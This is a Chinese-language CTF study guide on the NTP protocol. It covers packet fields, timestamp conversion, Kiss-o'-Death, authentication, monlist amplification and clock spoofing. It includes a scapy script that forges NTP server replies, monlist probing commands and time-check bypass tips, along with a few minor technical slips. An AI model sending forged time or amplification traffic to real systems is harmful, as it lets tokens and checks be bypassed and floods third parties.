---
title: "CTF Misc - NTP 协议与时间伪造"
categories: ["misc"]
topics:
  - "NTP 报文结构与时间戳换算"
  - "分层、Reference ID 与 KoD 报文"
  - "对称密钥认证与 NTS"
  - "monlist 放大与反射滥用"
  - "时间回拨对校验逻辑的影响"
signals:
  - "UDP 123 端口出现 48 字节定长二进制载荷"
  - "抓包首字节形如 0x1b 或 0xe3（LI+VN+Mode 位域）"
  - "响应 stratum=0 且 refid 为 RATE/DENY/RSTR"
  - "pcap 中出现 mode 7 控制报文（0x16/0x17）"
  - "题目要求把 1900 纪元秒换算成 Unix 时间"
  - "程序里出现 faketime 或 LD_PRELOAD 字样"
  - "服务端用时间差判定 token 有效期"
load_when: "题目涉及 UDP 123、48 字节时间戳载荷、时间校验绕过、伪造 NTP 响应或 chrony/ntpd 配置时加载"
---

# CTF Misc - NTP 协议与时间伪造

> **适用版本**：NTPv4（RFC 5905）为主，兼容 NTPv3（RFC 1305）与 SNTP（RFC 4330）；chrony 3.x–4.x、ntpd 4.2.8 系列；NTS 见 RFC 8915
> **最后更新**：2026-12-13
> **覆盖**：48 字节报文逐字段、1900 纪元换算、stratum/refid/KoD、MD5 对称认证与 NTS、monlist 放大、时间伪造面
> **参考**：RFC 5905、RFC 8915、RFC 4330、chrony 文档、ntp.org 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判据

1. 看到 UDP 123 上出现长度恰为 48 字节（或 48+4+16）的二进制块，说明是标准 NTP 报文，而不是 SSH 或 DNS 走错端口。
2. 首字节低 3 位是 Mode：`0x1b`=27 表示 VN3/Mode3（客户端请求），`0x24`=36 表示 VN4/Mode4（服务端应答），`0xe3`=227 表示 VN4/Mode3。
3. 第 2 字节是 stratum；取值为 0 且 refid 是可打印 ASCII（如 `RATE`、`DENY`），说明这是 Kiss-o'-Death 报文，服务端在拒绝服务而不是给时间。
4. 第 4–7、8–11 字节若明显大于 1 且为定点小数格式，说明对应 root delay / root dispersion，可用于判断链路质量与是否异常。
5. 时间戳字段是 64 位定点数：高 32 位是自 1900-01-01 起的秒数，低 32 位是小数部分；看到 `0x00000000xxxxxxxx` 形式说明是相对时间或伪造值。
6. 报文长度超过 48 字节且尾部有 4 字节 Key ID + 16 字节 MD5，说明启用了对称密钥认证（`ntp.keys`）。
7. 出现 mode 7（首字节 `0x16`/`0x17`）说明是 NTP 控制/私有报文，`monlist` 请求就在这一类里。
8. 抓包里同一源 IP 对大量不同目标发 48 字节请求、响应远大于请求，说明是反射放大而不是正常对时。
9. 题目给的"服务器时间"与 `date -u` 相差整分钟/整小时，说明时间被刻意偏移，校验逻辑依赖该偏移。
10. 程序里出现 `LD_PRELOAD=libfaketime.so` 或 `faketime` 命令，说明题目允许或要求篡改本地时间。

### 决策

- 看到 UDP 123 但报文长度不是 48 的整数倍 → 先假设含扩展字段或 MAC，按 `48 + 4 + 16` 切分再解析。
- 看到 stratum=0 → 立即读 refid 转字符串；`RATE`/`DENY` 意味着被限速，需要降频或换源，继续重试只会更糟。
- 看到 mode=3 且目标是内网地址 → 考虑伪造服务端响应（需要能预测客户端期望的 origin timestamp）。
- 看到时间校验代码只做 `abs(now - ts) < N` → 双向可绕；只做 `now - ts < N` → 可用未来时间戳绕过。
- 看到 `chronyc tracking` 里 `System time` 偏差巨大 → 说明系统时钟被改过，取证要从 `adjtimex`/`timedatectl` 反推。
- 看到题目要求"证明某时刻服务器时间" → 优先找 NTP 响应或 `timedatectl` 日志，而不是算本地时间。

### 补测清单（按序执行，命中即止）

1. `tshark -r x.pcap -Y ntp -c 5 -x` 看原始字节，先确认是不是 48 字节结构。
2. `capinfos x.pcap` 确认时间范围与包数，判断是否存在单向流量（反射特征）。
3. 解析 mode 与 stratum，遇到 0 就读 refid 字符串。
4. 把所有时间戳字段按 `秒-2208988800` 换算成 Unix 时间，与实际抓包时间对照。
5. `nmap -sU -p123 --script ntp-info,ntp-monlist <ip>` 对存活目标做一次探测。
6. 若涉及本地时间校验，先 `date -u`、`timedatectl`、`cat /etc/chrony.conf` 三连。

## 核心知识点

### 1. 48 字节报文逐字段

- 字节 0：LI(2 bit) | VN(3 bit) | Mode(3 bit)，是唯一需要位运算拆的字段。
- 字节 1：Stratum，0 表示 KoD/未同步，1 表示一级源，16 表示未同步，其余为层级。
- 字节 2：Poll，以 2 的幂表示最大轮询间隔；字节 3：Precision，有符号补码，表示 2 的负幂。
- 字节 4–7：Root Delay（16.16 定点）；字节 8–11：Root Dispersion（16.16 定点）。
- 字节 12–15：Reference ID，stratum=1 时是 4 字符 ASCII 源标识（如 `GPS\0`、`PPS\0`），stratum≥2 时是上游 IPv4。
- 字节 16–23 / 24–31 / 32–39 / 40–47：Reference / Origin / Receive / Transmit 四个 64 位时间戳。
- Origin 时间戳必须回显客户端请求里的 Transmit 值，这是客户端防伪造的关键校验点。
- 认证尾部：4 字节 Key ID + 16 字节 MD5（RFC 5905 附录 A），总长变为 68 字节。
- 位域是 MSB 优先，`LI = b>>6`、`VN = (b>>3)&7`、`Mode = b&7`。

| 偏移 | 长度 | 字段 | 判读要点 |
| --- | --- | --- | --- |
| 0 | 1 | LI/VN/Mode | 0x1b=客户端请求，0x24=服务端应答 |
| 1 | 1 | Stratum | 0 为 KoD，16 为未同步 |
| 2 | 1 | Poll | 6 表示 64 秒间隔 |
| 3 | 1 | Precision | 有符号，-20 表示约 1 微秒 |
| 12 | 4 | RefID | stratum=1 时是 ASCII，≥2 时是 IPv4 |
| 16 | 8 | Reference TS | 上次同步时刻 |
| 24 | 8 | Origin TS | 必须等于请求的 Transmit |
| 40 | 8 | Transmit TS | 服务端发报时刻 |

### 2. 64 位时间戳与纪元换算

- 纪元是 1900-01-01 00:00:00 UTC，Unix 纪元是 1970-01-01，两者相差 `2208988800` 秒。
- 高 32 位秒、低 32 位小数：`frac = low / 2**32`，精度约 233 皮秒。
- 32 位秒会在 2036-02-07 溢出进入下一纪元（era），NTPv4 用 era 号处理，但多数抓包工具直接当成负数或巨大值。
- 值为 0 的时间戳表示"未设置"，不是 1900 年，判读时要单独处理。
- `tshark` 输出的 `ntp.transmit_timestamp` 是 NTP 短格式（秒.小数），换算要自己减偏移。
- 计算时用整数除法避免浮点误差：`unix = sec - 2208988800`。
- 反向构造时：`sec = unix + 2208988800`，`frac = int((t - floor(t)) * 2**32)`。

```python
import struct, datetime

NTP_EPOCH = 2208988800

def parse_ts(b: bytes) -> float:
    sec, frac = struct.unpack(">II", b)
    if sec == 0 and frac == 0:
        return 0.0
    return (sec - NTP_EPOCH) + frac / 2**32

def build_ts(t: float) -> bytes:
    sec = int(t) + NTP_EPOCH
    frac = int((t - int(t)) * 2**32)
    return struct.pack(">II", sec, frac)

def parse_pkt(p: bytes) -> dict:
    li, vn, mode = p[0] >> 6, (p[0] >> 3) & 7, p[0] & 7
    return {"li": li, "vn": vn, "mode": mode, "stratum": p[1],
            "poll": p[2], "refid": p[12:16],
            "ref": parse_ts(p[16:24]), "org": parse_ts(p[24:32]),
            "rec": parse_ts(p[32:40]), "xmt": parse_ts(p[40:48])}
```

### 3. Stratum、RefID 与 Kiss-o'-Death

- stratum 0 是"未指定/KoD"，1 是一级（直连原子钟/GPS），2–15 是二级以下，16 是未同步。
- KoD 的 refid 是 4 字符码：`RATE`（超速）、`DENY`（拒绝）、`RSTR`（限制）、`INIT`（未初始化）、`STEP`（需跳变）。
- 客户端收到 KoD 应停止轮询该服务器并退避，CTF 里可利用"服务端被限速后返回 KoD"来判断请求频率边界。
- stratum=1 的 refid 是 ASCII 源名，可直接暴露硬件源类型（`GPS\0`、`PPS\0`、`LOCL`）。
- stratum≥2 的 refid 是上游服务器 IPv4 的四个字节，是追溯时间来源的关键线索。
- 伪造时把 stratum 设成 0 会被客户端当成 KoD 丢弃，设成 16 会被当成未同步丢弃，正常伪造用 1–3。
- `LOCL` 表示本地时钟，`INIT` 表示刚启动，两者都意味着"不可信时间"。

### 4. 模式与认证：MD5 与 NTS

- mode 1/2 是对称主动/被动（服务器间对时），mode 3/4 是客户端/服务端，mode 5 是广播，mode 6 是控制，mode 7 是私有（monlist 在此）。
- 广播模式下客户端只收不发，伪造只需单向发包，但需要猜准客户端监听窗口。
- 对称密钥认证：`/etc/ntp.keys` 里 `keyid type secret`，type 常用 `M`（MD5），报文尾部带 Key ID 与 16 字节摘要。
- 认证只覆盖报文前 48 字节，摘要输入为整个报文（含 Key ID 之前的字段），实现差异是常见坑。
- NTS（RFC 8915）用 TLS 握手协商 cookie 与主密钥，之后用 AEAD 保护扩展字段，是当前防伪造的主流方案。
- 看到 68 字节报文基本可判定"带 MD5 MAC"；NTS 报文更长且尾部有加密扩展字段。
- 认证失败时服务端通常静默丢包，不会返回错误，所以"无响应"也是一种判据。

### 5. monlist 与反射放大

- `monlist` 是 mode 7 私有请求，返回最近 600 个客户端记录，单次响应可达数 KB 到数十 KB，放大约 200–600 倍。
- 请求模式：`ntpdc -c monlist <ip>` 或 `ntpq -c monlist`（取决于实现），也可用 scapy 手搓。
- 放大攻击三要素：UDP 无握手、源 IP 可伪造、响应远大于请求；NTP 同时满足。
- 缓解手段是禁用 monlist、启用 `disable monitor`、在边界做速率限制与 BCP 38 反欺骗。
- 对应公开编号为 CVE-2013-5211，2014 年 US-CERT 发过专门告警。
- 判断是否被滥用：同一源 IP 短期内对海量目标发相同 48 字节请求，且本机未收到对应响应。
- CTF 中常见题型是"给定 pcap 统计放大倍数"，用请求/响应字节数直接相除即可。

### 6. 时间伪造的攻击面

- 客户端侧：伪造 NTP 响应需要猜中 Origin 时间戳（客户端请求的 Transmit），否则被丢弃；广播模式不需要。
- 服务端侧：若业务用 NTP 时间签发 token，攻击者控制上游即可把时间推前/推后。
- 本地侧：`faketime`、`LD_PRELOAD` 劫持 `clock_gettime`，或容器内 `CAP_SYS_TIME` 直接 `date -s`。
- 校验逻辑最常见缺陷是只比较上界（`now - ts < 300`）而不比较下界，导致"永远未来"的时间戳永不过期。
- 反过来只有下界（`ts - now > 0`）时可提交"过期但未到"的伪造时间。
- JWT 的 `iat/nbf/exp` 全部依赖同一时钟，时钟被控即三处同时失效。
- 取证时 `timedatectl`、`adjtimex --print`、`/var/lib/chrony/` 三处可还原时间线。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 协议/算法层（48 字节报文字段、1900 纪元换算、KoD 语义这些是否还成立）｜L2 实现/库层（chrony、ntpd、libfaketime 的具体版本行为）｜L3 工具/环境层（发行版默认时间源、容器能力位、NTS 部署率）｜L4 题型/出题层（CTF 拿 NTP 考什么）；L1 是这四层里最稳的，报文布局自 RFC 5905 定稿起一字未改。
- **L1｜48 字节报文与 1900 纪元**：仍然成立。首字节拆成 LI/VN/Mode（0x1b 即 VN3/Mode3，0xe3 即 VN4/Mode3），stratum=0 配 RATE/DENY/RSTR 就是 KoD，四个 64 位时间戳里 Origin 必须回显请求的 Transmit，NTP_EPOCH=2208988800 的偏移也照旧；解析器可以放心按固定偏移读字节，不存在"新版本改了布局"。
- **L1｜2036 年 32 位秒溢出**：窗口收窄（但未到点）。秒字段表示 1900 起算的 32 位无符号数，2036-02-07 溢出并进入下一 era，NTPv4 的 era 处理能把时钟跨过该点，老实现则直接回绕到 1900；写题目时间线或做长期取证时要把这个转折写进假设，而不是当成"遥远的问题"跳过。
- **L2｜chrony 4.5/4.6**：仍然成立。4.5（2023-12）与 4.6（2024-09）仍是主流发行版默认，chronyc tracking 给出的 Reference ID、System time、Last offset 是取证最直接的入口，chronyc sources -v 的 ^* 标记仍是判断谁在供时的第一手证据；命令与输出格式跨这两个版本基本没变。
- **L2｜ntpd 4.2.8**：仅历史题。参考实现多年停在 4.2.8，发行版重心已转向 chrony 与 systemd-timesyncd，仅在老系统与部分设备上还跑着；writeup 里的 ntpq -p 在 chrony 主机上要用 chronyc sources 替代，直接照抄会拿到 command not found。
- **L2｜对称密钥认证（Key ID + MD5）**：已失效（作为安全手段）。报文尾部 4 字节 Key ID 加 16 字节摘要的结构仍在，但 RFC 8573（2019）判定 MD5 不推荐用于 NTP 认证，实际部署里要么不开认证、要么走 NTS；题目给 68 字节报文时按"历史题"处理，别当成现役方案的范例。
- **L2｜NTS（RFC 8915）**：条件可用。它用 TLS 做密钥交换再加认证扩展字段，能真正解决伪造与放大，但公网部署率仍低，主流 chrony 4.x 支持而很多设备不支持；考到 NTS 时判据是看 123 端口之外是否还有 4460 的 TLS 流量，而不是只看 123 上的报文。
- **L3｜mode 7 monlist 放大**：已失效（公网层面）。2013–2014 年那轮清理之后，公网开放 monlist 的服务器基本被清完，默认配置也早已关闭该命令；但 pcap 统计题仍会拿一段历史流量让你算放大倍数（常见 200–600 倍区间），属于"利用已失效、分析仍成立"。
- **L3｜时间伪造与环境依赖**：条件可用。libfaketime 0.9.10（2023）靠 LD_PRELOAD 劫持 clock_gettime，对静态链接的 Go 二进制与走 vDSO 的调用无效，判据是先 file 看是否静态；真要改系统时钟需要 CAP_SYS_TIME，容器里必须显式 --cap-add，默认是拒的。
- **L3｜时间校验的常见缺口**：仍然成立。JWT 的 iat/nbf/exp、证书有效期、TOTP 窗口这类校验普遍只比上界不比下界，把客户端时间往前调一点就能绕；这是协议层的通病而不是某个 CVE，与 NTP 版本无关。
- **L4｜题型重心**：仍然成立但转向取证。早期题多考"构造一个伪造应答"，2023 年后更多给一份 pcap 让你还原服务器时间线、找出 KoD 与异常 stratum，或者给主机镜像让你从 chrony 的状态文件推最后一次同步时刻；答题重点从发包变成读报文与读状态。
- **验证**：tshark -r x.pcap -Y ntp -c 5 -x 看前 48 字节的 LI/VN/Mode 与 stratum 是否自洽，chronyc tracking 与 ntpq -p 二选一确认本机供时源，再用 date -u 与报文里的 Transmit 时间戳对一次差值，三处对得上才说明本文的解析口径与当前环境一致。

## 攻击链与解题流程

### Step 1

**目的**：确认流量里是否真有 NTP，并取出原始字节而不是只信协议解析器的摘要输出。

**命令**：
```bash
capinfos challenge.pcap | head -20
tshark -r challenge.pcap -Y "udp.port==123" -c 3 -x
tshark -r challenge.pcap -Y ntp -T fields -e frame.number -e ntp.stratum -e ntp.transmit_timestamp | head
```

**失败分支**：若 `-Y ntp` 一条都没有但确有 123 端口流量，说明载荷畸形，改用 `-T fields -e data.data` 导出十六进制手工切前 48 字节；若根本不是 123 端口，回到 `udp.port` 全量列一遍找 48 字节定长。

### Step 2

**目的**：拆位域，确定每个报文的 mode、stratum 与 refid，判断这批流量是"正常对时""KoD 拒绝"还是"放大滥用"。

**命令**：
```bash
tshark -r challenge.pcap -Y "udp.port==123" -T fields \
  -e ip.src -e ip.dst -e udp.length -e data.data | head
python3 - <<'PY'
import binascii
pkt = binascii.unhexlify("1b0004fa0000000000000000")
print(pkt[0] >> 6, (pkt[0] >> 3) & 7, pkt[0] & 7, pkt[1])
PY
```

**失败分支**：若 mode 落在 6/7，按控制报文另写解析器（控制报文有 sequence/status/associd 字段）；若首字节恒为 0，可能是加密或自定义封装，转去 `strings` 找端口号线索。

### Step 3

**目的**：把四个 64 位时间戳换算成可读时间，与抓包时间对齐，找出被篡改的字段。

**命令**：
```bash
python3 - <<'PY'
import struct, datetime
NTP_EPOCH = 2208988800
def ts(b):
    s, f = struct.unpack(">II", b)
    return datetime.datetime.utcfromtimestamp(s - NTP_EPOCH) if s else None
raw = bytes.fromhex("e3000000000000000000000000000000" + "00"*32)
print(ts(raw[40:48]))
PY
tshark -r challenge.pcap -Y ntp -T fields -e frame.time_epoch -e ntp.xmt
```

**失败分支**：若换算结果落在 1900 年附近，说明字段没除以 2^32 或读错了偏移；若为负值，说明碰上了 2036 纪元翻转，需要加 `2**32` 秒再看。

### Step 4

**目的**：判定题目的利用方向——放大统计、协议逆向，还是时间校验绕过。

**命令**：
```bash
# 方向 A：放大倍数
tshark -r challenge.pcap -Y "udp.port==123" -T fields -e udp.length \
  | awk '{s+=$1; n++} END {print "avg", s/n, "pkts", n}'
# 方向 B：是否含认证尾部
tshark -r challenge.pcap -Y "ntp" -T fields -e ntp.length | sort | uniq -c
# 方向 C：本地时间依赖
grep -rn "time()\|clock_gettime\|datetime.now" src/ | head
```

**失败分支**：若统计不出明显放大比，直接统计 `ip.src` 去重数；若既无放大也无认证，转向"伪造响应"——用 Step 3 的 Origin 值构造应答，见 Step 5。

### Step 5

**目的**：复现利用。要么伪造一份能通过校验的 NTP 响应，要么在本地把时间改成题目要求的值。

**命令**：
```bash
# 伪造服务端应答（需已知客户端请求的 Transmit 时间戳）
python3 - <<'PY'
from scapy.all import *
import struct, time
NTP_EPOCH = 2208988800
def ts(t):
    return struct.pack(">II", int(t)+NTP_EPOCH, int((t-int(t))*2**32))
p = b"\x24\x02\x06\xec" + b"\x00"*8 + b"LOCL" + ts(time.time())
p += b"\x00"*8 + ts(time.time()-1) + ts(time.time())   # org/rec/xmt
send(IP(dst="10.0.0.5")/UDP(sport=123, dport=123)/Raw(p), verbose=0)
PY
# 本地时间伪造
faketime '2024-05-01 10:00:00' ./challenge
```

**失败分支**：若客户端校验 Origin 不匹配，先抓一次真实请求取 `xmt` 再回填；若 `faketime` 对静态链接程序无效，改用 `date -s`（需 root）或起一个假 NTP 服务端配合客户端强制同步。

## 常见变体与绕过

- **NTPv3 老报文**：VN=3，Mode 位不变；判据是首字节 `0x1b`/`0x23`，解析逻辑与 v4 一致但无扩展字段。
- **SNTP 简化实现**：只填 Transmit 与 Origin，其余字段为 0；判据是 stratum 与 root delay 全 0，客户端只看 Transmit。
- **带 MD5 MAC 的 68 字节报文**：尾部 4 字节 Key ID + 16 字节摘要；判据是 `udp.length` 恒为 68（无载荷时）。
- **NTS 加密扩展**：报文尾部为 AEAD 保护的扩展字段；判据是长度 > 68 且尾部熵很高，无法用明文结构解析。
- **KoD 诱导退避**：服务端返回 `RATE`；判据是 stratum=0 且 refid 为 `RATE`，继续高频请求会被持续拒绝。
- **广播模式伪造**：mode 5 单向广播；判据是源地址为广播/组播、无对应请求，客户端只收不发。
- **2036 纪元翻转**：32 位秒溢出；判据是换算出的时间落在 1900 年前后，需加 `2**32` 秒修正。
- **接口层时间伪造**：`LD_PRELOAD` 劫持 `clock_gettime`；判据是 `strace -e trace=clock_gettime` 输出被拦截或返回异常常量。
- **只校验上界的时间比较**：`now - ts < 300`；判据是提交一个 2099 年的时间戳仍被判为有效。
- **时区混淆**：服务端用本地时间拼 `datetime` 再比较 UTC 时间戳；判据是固定偏移恰为时区差的整数倍（如 28800 秒）。
- **chrony makestep 跳变**：启动时一次性跳变时钟；判据是 `/var/log/chrony/` 里有 `System clock was stepped` 记录。
- **容器内 CAP_SYS_TIME 缺失**：`date -s` 报 `Operation not permitted`；判据是能力位缺失，改走 `faketime` 或伪造响应路线。

## 工具与脚本模板

1. `tshark -Y ntp -T fields -e ntp.stratum -e ntp.refid` — 批量导出关键字段，避免逐包点开。
2. `tshark -x` — 十六进制转储，畸形报文必须看原始字节。
3. `capinfos x.pcap` — 快速拿到时间范围、包数、平均长度，判断是否单向流量。
4. `scapy` — 手工构造/发送 48 字节 NTP 报文，`send(IP()/UDP(sport=123,dport=123)/Raw(p))`。
5. `nmap -sU -p123 --script ntp-info,ntp-monlist` — 探测版本与 monlist 可用性。
6. `ntpdc -c monlist <ip>` / `ntpq -c monlist` — 直接触发 monlist（老版本才有）。
7. `chronyc tracking` / `chronyc sources -v` — 读本地同步状态、偏差、上游列表。
8. `ntpq -p` — ntpd 的对等体表，`*` 表示当前同步源。
9. `timedatectl` / `adjtimex --print` — 读内核时钟状态与频率偏移，取证用。
10. `faketime`（libfaketime）— `LD_PRELOAD` 改时间，`faketime -f '+1d' cmd` 支持偏移表达式。
11. `date -u -d @<epoch>` — 秒级时间戳直接转 UTC 可读时间。

```bash
#!/usr/bin/env bash
# 依赖: tshark, python3
# 用法: ./ntp_triage.sh capture.pcap
set -euo pipefail
PCAP="${1:?usage: $0 capture.pcap}"

echo "== 1. 端口123流量概览 =="
tshark -r "$PCAP" -Y "udp.port==123" -T fields -e ip.src -e ip.dst -e udp.length \
  | awk -F'\t' '{c[$1"->"$2]++; s+=$3; n++} END {for(k in c) print c[k], k; printf "avg_len=%.1f pkts=%d\n", s/n, n}' \
  | sort -rn | head -10

echo "== 2. 模式/层/参考ID =="
tshark -r "$PCAP" -Y "udp.port==123" -T fields -e data.data 2>/dev/null \
  | awk 'NF' | while read -r h; do
      b0=$(printf "%d" 0x${h:0:2})
      echo "mode=$((b0 & 7)) vn=$(((b0 >> 3) & 7)) stratum=$((16#${h:2:2})) refid=$(echo -n "${h:24:8}" | xxd -r -p | strings -n1 2>/dev/null || true)"
    done | sort | uniq -c | sort -rn | head
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 换算出的时间在 1900 年 | 忘了减 `2208988800` | 统一用整数：`unix = sec - 2208988800` |
| 时间是负数或巨大值 | 32 位秒 2036 溢出/纪元未处理 | 检测 `sec < 2208988800` 时加 `2**32` |
| 报文解析全乱 | 把 4 字节 MAC 当成扩展字段 | 先看 `udp.length`，68 字节即含 MAC |
| 服务端一直不回包 | 请求带认证但密钥不对 | 去掉 MAC 或从 `ntp.keys` 取 keyid |
| monlist 无响应 | 目标已 `disable monitor` | 换目标或改用 mode 3 统计 |
| `date -s` 失败 | 容器无 `CAP_SYS_TIME` | 用 `faketime` 或伪造 NTP 响应 |
| 解码 refid 乱码 | stratum≥2 时 refid 是 IPv4 | 用 `socket.inet_ntoa` 而不是 `strings` |
| 校验绕过失败 | 逻辑有下界且服务端时钟可信 | 先攻时钟源，再攻 token |

### 验证

- 验证：把解析出的 `Transmit` 与美国/本地实际抓包时间对比，误差应在秒级以内，否则说明纪元或字节序有错。
- 验证：对同一报文用 `tshark` 与自写脚本解析，`stratum/refid/mode` 三项必须完全一致。
- 验证：手工构造的伪造报文被真实客户端接受（客户端进入 synchronized 状态），才算伪造成功。
- 验证：`chronyc tracking` 里 `System time` 偏差在你修改后确实变化了对应量，才算时钟被改写。
- 验证：时间绕过必须看到服务端返回成功业务响应（而非 200 空壳），否则不能算绕过。

## 进阶方向

1. 复现 monlist 放大的完整测算：用 scapy 构造请求，统计响应字节数，验证 200–600 倍区间。
2. 实现一个最小 NTS 客户端，观察 cookie 协商与扩展字段长度变化，验证"普通抓包看不到时间戳明文"的边界。
3. 研究客户端对 Origin 的校验强度：把 Origin 置 0 后观察不同实现（ntpd/chrony/busybox）的接受率。
4. 在容器里做时间伪造的三条路径对比：`CAP_SYS_TIME`、`faketime`、伪造上游 NTP，分别测量对 JWT `exp` 的影响。
5. 分析 chrony 的 `makestep` 与 `maxslewrate` 在"慢速拖时间"攻击下的表现，量化可拖动的秒数上限。
6. 用 eBPF/kprobe 观测 `clock_gettime` 被劫持时的调用栈，验证取证能否发现 LD_PRELOAD。
7. 构造 2036 纪元翻转的测试向量，验证常见解析库（Wireshark/pyshark/scapy）是否会算错。

## 参考来源

1. [RFC 5905 - Network Time Protocol Version 4: Protocol and Algorithms Specification](https://www.rfc-editor.org/rfc/rfc5905)（访问于 2026-12-13）
2. [RFC 8915 - Network Time Security for NTP](https://www.rfc-editor.org/rfc/rfc8915)（访问于 2026-12-13）
3. [RFC 4330 - Simple Network Time Protocol (SNTP) Version 4](https://www.rfc-editor.org/rfc/rfc4330)（访问于 2026-12-13）
4. [NTP Project Documentation](https://www.ntp.org/documentation/)（访问于 2026-12-13）
5. [chrony 项目文档](https://chrony-project.org/documentation.html)（访问于 2026-12-13）
6. [libfaketime（faketime）项目仓库](https://github.com/wolfcw/libfaketime)（访问于 2026-12-13）
7. [NVD - CVE-2013-5211（NTP monlist 放大）](https://nvd.nist.gov/vuln/detail/CVE-2013-5211)（访问于 2026-12-13）
8. [Wikipedia - Network Time Protocol](https://en.wikipedia.org/wiki/Network_Time_Protocol)（访问于 2026-12-13）
